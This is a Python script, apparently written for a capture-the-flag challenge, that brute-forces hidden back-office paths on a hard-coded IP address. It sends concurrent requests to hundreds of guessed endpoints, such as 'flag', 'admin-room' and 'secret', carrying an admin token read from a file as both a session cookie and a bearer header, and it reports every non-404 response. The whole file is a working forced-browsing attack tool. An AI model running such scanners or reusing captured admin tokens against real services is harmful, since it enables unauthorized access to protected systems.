import urllib.request,urllib.error,concurrent.futures,time
B="http://20.207.193.56:8796"
ADMIN=open('admin_token.txt').read().strip()
leaves=[l.strip() for l in open('room_compounds.txt') if l.strip()]
leaves += ["room","rooms","decisions","decision","flag","real_flag","me","whoami","session","enter","access","grant","proof","prove","reach","status","config","dashboard","admin","home","index","panel","console","overview","invite","accept","join","open","unlock","admit","dash","main","start","login","signin","auth","token","key","secret","secret-room","admin-room","backoffice","backoffice-admin","backoffice-room","the-room","backend","control","ops"]
leaves=sorted(set(leaves))
prefixes=["/back-office/","/api/back-office/","/api/back_office/","/back_office/","/api/backOffice/","/backOffice/","/api/v1/backoffice/","/api/v1/back-office/"]
paths=sorted(set([p+l for p in prefixes for l in leaves]+["/back-office","/api/back-office","/api/back_office","/back_office","/backOffice","/api/backOffice"]))
print("paths",len(paths),flush=True)
def get(p):
    req=urllib.request.Request(B+p,headers={"Cookie":"ct_session="+ADMIN,"Authorization":"Bearer "+ADMIN})
    for _ in range(2):
        try:
            with urllib.request.urlopen(req,timeout=12) as r: return p,r.status,r.read(200)
        except urllib.error.HTTPError as e: return p,e.code,e.read(200)
        except Exception: time.sleep(0.3)
    return p,-1,b""
hits=0
with concurrent.futures.ThreadPoolExecutor(max_workers=12) as ex:
    for p,st,b in ex.map(get,paths):
        if st!=-1 and st!=404 and b"404 Not Found" not in b:
            hits+=1; print("HIT",st,p,repr(b[:160]),flush=True)
print("DONE hits",hits,flush=True)
